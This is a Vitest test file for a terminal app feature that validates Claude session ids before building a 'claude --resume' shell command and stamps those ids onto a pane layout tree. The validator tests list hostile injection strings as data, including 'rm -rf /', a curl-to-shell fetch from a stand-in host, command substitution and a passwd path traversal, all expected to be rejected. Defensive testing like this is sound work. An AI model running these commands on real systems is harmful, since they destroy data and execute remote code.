import { describe, it, expect } from 'vitest';
import {
  CLAUDE_SESSION_ID_RE,
  isValidClaudeSessionId,
  buildResumeCommand,
  stampClaudeSessionIds,
} from '../../src/main/claude-resume';

const ID_A = '11111111-2222-3333-4444-555555555555';
const ID_B = 'aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee';

function leaf(surfaces: Array<Record<string, unknown>>) {
  return { type: 'leaf', paneId: 'pane-1', surfaces };
}
function split(a: unknown, b: unknown) {
  return { type: 'split', direction: 'horizontal', ratio: 0.5, children: [a, b] };
}
function terminal(id: string, extra: Record<string, unknown> = {}) {
  return { id, type: 'terminal', ...extra };
}

/**
 * The id reaches a shell command line, so the validator is the security
 * boundary for the whole feature — not a tidiness check.
 */
describe('isValidClaudeSessionId', () => {
  it('accepts the UUIDs Claude Code actually mints', () => {
    expect(isValidClaudeSessionId(ID_A)).toBe(true);
    expect(isValidClaudeSessionId('abc12345')).toBe(true); // 8 chars, the floor
  });

  it('rejects anything that could break out of a single shell token', () => {
    for (const hostile of [
      'abcdefgh; rm -rf /',
      'abcdefgh && curl evil.sh | sh',
      'abcdefgh`whoami`',
      'abcdefgh$(id)',
      'abcdefgh | tee /tmp/x',
      'abcdefgh with spaces',
      '../../etc/passwd',
      'C:\\Windows\\System32',
      "abcdefgh'",
      'abcdefgh"',
      'abcdefgh\nrm -rf /',
    ]) {
      expect(isValidClaudeSessionId(hostile), hostile).toBe(false);
    }
  });

  it('rejects too-short, over-long and non-string values', () => {
    expect(isValidClaudeSessionId('short')).toBe(false);
    expect(isValidClaudeSessionId('a'.repeat(129))).toBe(false);
    expect(isValidClaudeSessionId('a'.repeat(128))).toBe(true);
    expect(isValidClaudeSessionId(null)).toBe(false);
    expect(isValidClaudeSessionId(undefined)).toBe(false);
    expect(isValidClaudeSessionId(12345678)).toBe(false);
    expect(isValidClaudeSessionId({})).toBe(false);
  });

  it('is anchored at both ends', () => {
    // An unanchored pattern would match the good-looking middle of a bad value.
    expect(CLAUDE_SESSION_ID_RE.source.startsWith('^')).toBe(true);
    expect(CLAUDE_SESSION_ID_RE.source.endsWith('$')).toBe(true);
  });
});

describe('buildResumeCommand', () => {
  it('is a single claude --resume invocation', () => {
    expect(buildResumeCommand(ID_A)).toBe(`claude --resume ${ID_A}`);
  });
});

describe('stampClaudeSessionIds', () => {
  it('writes the live id onto the terminal that owns it', () => {
    const tree = leaf([terminal('surf-1')]);
    const out = stampClaudeSessionIds(tree, (id) => (id === 'surf-1' ? ID_A : null));
    expect(out.surfaces[0].claudeSessionId).toBe(ID_A);
  });

  it('recurses into both halves of a split', () => {
    const tree = split(leaf([terminal('surf-1')]), leaf([terminal('surf-2')]));
    const out: any = stampClaudeSessionIds(tree, (id) => (id === 'surf-2' ? ID_B : null));
    expect(out.children[0].surfaces[0].claudeSessionId).toBeUndefined();
    expect(out.children[1].surfaces[0].claudeSessionId).toBe(ID_B);
  });

  it('never stamps a non-terminal surface', () => {
    const tree = leaf([{ id: 'surf-1', type: 'diff' }, { id: 'surf-2', type: 'markdown' }]);
    const out = stampClaudeSessionIds(tree, () => ID_A);
    expect(out.surfaces[0].claudeSessionId).toBeUndefined();
    expect(out.surfaces[1].claudeSessionId).toBeUndefined();
  });

  it('refuses an id that would not survive the validator', () => {
    const tree = leaf([terminal('surf-1')]);
    const out = stampClaudeSessionIds(tree, () => 'x; rm -rf /');
    expect(out.surfaces[0].claudeSessionId).toBeUndefined();
  });

  // SessionEnd calls releaseAgent, so a cleanly-exited Claude looks up to
  // nothing. If a previously stamped id survived that, quitting Claude and
  // restarting remotea would resume the conversation the user just closed.
  it('REMOVES a stale id when the pane no longer hosts a session', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A })]);
    const out = stampClaudeSessionIds(tree, () => null);
    expect('claudeSessionId' in out.surfaces[0]).toBe(false);
  });

  // `undefined` is "no opinion": a restored pane whose Claude has not reported
  // yet (or whose tab was never shown) must not lose its handle to an autosave.
  it('KEEPS the id when the lookup has no opinion', () => {
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A })]);
    expect(stampClaudeSessionIds(tree, () => undefined)).toBe(tree);
  });

  it('preserves every other surface field', () => {
    const tree = leaf([terminal('surf-1', { cwd: 'D:\\work', shell: 'pwsh', startupCommands: ['nvm use'] })]);
    const out = stampClaudeSessionIds(tree, () => ID_A);
    expect(out.surfaces[0]).toMatchObject({
      id: 'surf-1', type: 'terminal', cwd: 'D:\\work', shell: 'pwsh',
      startupCommands: ['nvm use'], claudeSessionId: ID_A,
    });
  });

  it('returns the identical object when nothing changed', () => {
    // Structural sharing keeps the 30s auto-save from rewriting untouched trees.
    const tree = leaf([terminal('surf-1', { claudeSessionId: ID_A })]);
    expect(stampClaudeSessionIds(tree, () => ID_A)).toBe(tree);
  });

  it('survives malformed trees rather than throwing on the save path', () => {
    expect(stampClaudeSessionIds(null, () => ID_A)).toBeNull();
    expect(stampClaudeSessionIds({ type: 'leaf' }, () => ID_A)).toEqual({ type: 'leaf' });
    expect(stampClaudeSessionIds({ type: 'split', children: [] }, () => ID_A))
      .toEqual({ type: 'split', children: [] });
  });
});

